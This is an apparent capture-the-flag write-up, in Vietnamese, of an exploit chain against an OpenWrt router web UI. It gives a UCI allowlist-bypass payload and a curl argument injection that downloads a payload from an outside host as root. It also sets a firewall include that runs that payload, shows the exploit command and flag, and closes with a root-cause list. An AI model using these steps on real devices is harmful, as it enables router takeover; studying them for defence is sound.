# BrunRouter — Embedded

## Tóm tắt

BrunRouter là một OpenWrt x86 chạy trong QEMU. Web UI Python lắng nghe trên
port 80 và không có authentication. Web UI chạy bằng quyền root thông qua
procd.

Flag không nằm trực tiếp trong image sau khi boot. Service
`/opt/flagreader/serveflag` đọc `/opt/flag.txt`, xoá file, rồi phục vụ flag qua
SysV message queue. Chương trình `/opt/flagreader/readflag` là client để lấy
flag sau khi có command execution.

## 1. UCI package allowlist bypass

`webui/ucilib.py` chỉ cho phép các package:

```python
CONFIGS = ("network", "wireless", "firewall", "dhcp", "system")
```

Trong `/backup/import`, validator xử lý từng dòng bằng `split()` và chỉ kiểm
tra token đầu tiên. Ngược lại, UCI parser hỗ trợ nhiều lệnh trên cùng dòng,
ngăn cách bằng `;`.

Payload:

```text
package system ; package brunroute
```

Python validator thấy package `system`, nhưng UCI thực thi cả lệnh thứ hai và
chuyển sang package `brunroute`. Từ đó có thể thay đổi option ẩn:

```text
config brunroute 'internal'
    option pinghosts '...'
```

## 2. Command-argument injection trong `/ping`

Endpoint `/ping` chạy:

```python
hosts = ucilib.get_unchecked("brunroute", "internal", "pinghosts")
ucilib._run("curl", "--fail-early", *hosts.split(" "))
```

Giá trị không được dùng qua shell, nhưng attacker kiểm soát từng argument
của `curl`. Vì vậy có thể chèn `--output`:

```text
--output /tmp/payload.sh https://httpbin.org/base64/<PAYLOAD_BASE64>
```

`curl` chạy dưới quyền root nên payload được ghi vào `/tmp/payload.sh` bằng
quyền root. Script exploit dùng HTTPBin chỉ như một nguồn HTTP trả về nội
dung base64; có thể thay bằng web server tùy ý.

## 3. Firewall include để thực thi script

Không nên import một firewall package chỉ chứa section mới, vì `/backup/import`
có thể thay thế toàn bộ firewall config và làm mất kết nối.

Thay vào đó, thêm section bằng API UCI thông thường:

```http
POST /config/firewall/pwn
Content-Type: application/json
```

```json
{
  "type": "include",
  "values": {
    "enabled": true,
    "type": "script",
    "path": "/tmp/payload.sh",
    "fw4_compatible": true
  }
}
```

Sau đó commit:

```http
POST /changes/commit
```

Khi firewall reload, fw4 source script include bằng shell. Payload thực thi:

```sh
/opt/flagreader/readflag > /opt/webui/static/flag.txt
```

`/static/<path>` phục vụ file trong static directory, nên flag đọc được bằng:

```http
GET /static/flag.txt
```

## 4. Exploit script

Chạy:

```sh
python3 exploit.py \
  https://brunrouter-17f43488eee9d437-global.challs.brunnerne.xyz
```

Script tương ứng nằm tại [exploit.py](./exploit.py). Kết quả của instance đã
verify:

```text
Flag: brunner{m4yb3_d0nt_sl0p_r0ut3rs}
```

## Root cause

- Web UI không có authentication.
- Web UI chạy bằng root.
- UCI import validator không đồng nhất với parser UCI.
- `/ping` chuyển dữ liệu attacker-controlled thành argument của `curl`.
- Firewall include cho phép root shell execution.
- Static file handler cho phép đọc file được payload ghi vào web root.
